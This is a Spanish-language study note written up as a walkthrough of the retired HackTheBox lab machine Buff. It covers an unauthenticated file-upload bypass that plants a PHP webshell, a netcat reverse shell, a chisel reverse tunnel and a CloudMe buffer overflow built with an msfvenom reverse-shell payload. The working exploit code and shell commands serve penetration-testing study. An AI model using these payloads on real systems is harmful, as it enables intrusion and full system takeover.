---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Buff"
formato: máquina
leido: 
aliases:
  - HTB Buff
  - Buff
tags:
  - dominio/web
  - plataforma/windows
---

# @htb-buff

## De qué va

Máquina **Buff** de HackTheBox (Windows, Fácil, retirada). Cadena **web → SYSTEM**: un **Gym Management System 1.0** con subida de archivos sin autenticación da RCE, y el privesc es un **buffer overflow en CloudMe 1.11.2** que corre sólo en loopback, al que llego con un **túnel reverso (chisel)**.

## Cadena en una línea

`nmap` → `:8080` Apache/PHP con **Gym Management System 1.0** → **file upload no autenticado** (`upload.php`, doble extensión `.php.png` + magic bytes PNG, nombre controlado por el parámetro `id`) → webshell PHP → `nc.exe` → reverse shell como `shaun` → en `Downloads` hay `CloudMe_1112.exe`, servicio en `127.0.0.1:8888` → **chisel** reverse para exponer el 8888 → **BOF en CloudMe 1.11.2** (`msfvenom`, EIP a `PUSH ESP ; RET`) → shell como `nt authority\system`.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -p- -sS --min-rate 3000` + `-sCV` → `:8080` Apache con PHP 7.4.6.
> 2. El sitio es un gimnasio; la página `/contact` revela el stack: **Gym Management System 1.0**.

^recon

## Foothold — file upload no autenticado (Gym Management 1.0)

> **Técnica:** [[File upload - bypass de validación]] · [[File upload bypass - matriz de referencia]] · [[Webshell]] · [[Traer herramientas al objetivo]]
>
> 1. `upload.php` tiene dos fallos: no exige sesión, y valida la extensión/`Content-Type` de forma superficial. El nombre final se arma concatenando el parámetro **`id`** de la URL, así que controlo cómo se guarda el archivo.
> 2. Bypass: subo `test.php.png` con **magic bytes de PNG** al inicio y el payload PHP detrás, apuntando `?id=test.php` para que quede como `.php`.
>    ```python
>    png = b'\x89\x50\x4e\x47\x0d\x0a\x1a'
>    php = b'<?php echo shell_exec($_GET["cmd"]); ?>'
>    files = {'file': ('test.php.png', png + b'\n' + php, 'image/png')}
>    requests.post("http://<IP>:8080/upload.php?id=test.php", files=files, data={'pupload':'upload'})
>    ```
> 3. Webshell en `/upload/test.php?cmd=`. Para shell estable descargo `nc.exe` con `powershell Invoke-WebRequest` y lo ejecuto contra mi listener.
> 4. **Confirma:** reverse shell como `shaun`; `user.txt`.

^foothold

## Pivote — servicio local en loopback

> **Técnica:** [[Traer herramientas al objetivo]] · [[Transferencia de archivos - matriz de referencia]]
>
> 1. En `C:\Users\shaun\Downloads` hay `CloudMe_1112.exe`. `netstat -an | findstr LISTENING` confirma un servicio en `127.0.0.1:8888`, **sólo accesible localmente**.
> 2. Monto un túnel reverso con **chisel**: servidor en mi máquina (`./chisel server -p 9999 --reverse`), cliente en la víctima (`chisel.exe client 10.10.14.x:9999 R:8888:127.0.0.1:8888`). Ahora mi `localhost:8888` sale al 8888 de la víctima.

^pivote

## Root — buffer overflow en CloudMe 1.11.2

> **Técnica:** [[Payload generado con msfvenom]] · [[msfvenom - matriz de referencia]] · [[Shell - conexión reversa]]
>
> 1. CloudMe 1.11.2 es vulnerable a un **stack buffer overflow** clásico (Exploit-DB). Genero shellcode evitando bad chars:
>    ```bash
>    msfvenom -p windows/shell_reverse_tcp LHOST=10.10.14.x LPORT=443 EXITFUNC=thread -b "\x00\x0d\x0a" -f python
>    ```
> 2. Estructura del payload: `1052` de padding, EIP sobrescrito con la dirección de un gadget `PUSH ESP ; RET`, NOPs y el shellcode. Lo disparo contra `127.0.0.1:8888` (el extremo del túnel).
> 3. **Confirma:** shell como `nt authority\system`; `root.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[File upload - bypass de validación]] · [[Webshell]] · [[Payload generado con msfvenom]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-buff`)
- [ ] Fuera del scope actual del vault: **buffer overflow de stack** (exploit dev) y **pivoting/port forwarding con chisel** no están modelados todavía. Si se abre ese dominio, Buff es el caso de referencia del BOF-sobre-loopback.

## Notas

Dos ideas: el file upload se rompe por el **nombre controlado** más que por el bypass de tipo (el `id` decide la extensión final), y el privesc depende de **descubrir un servicio que sólo escucha en loopback** — el `netstat` interno vale más que cualquier escaneo externo, y el túnel reverso es lo que vuelve explotable algo que desde afuera no existía.
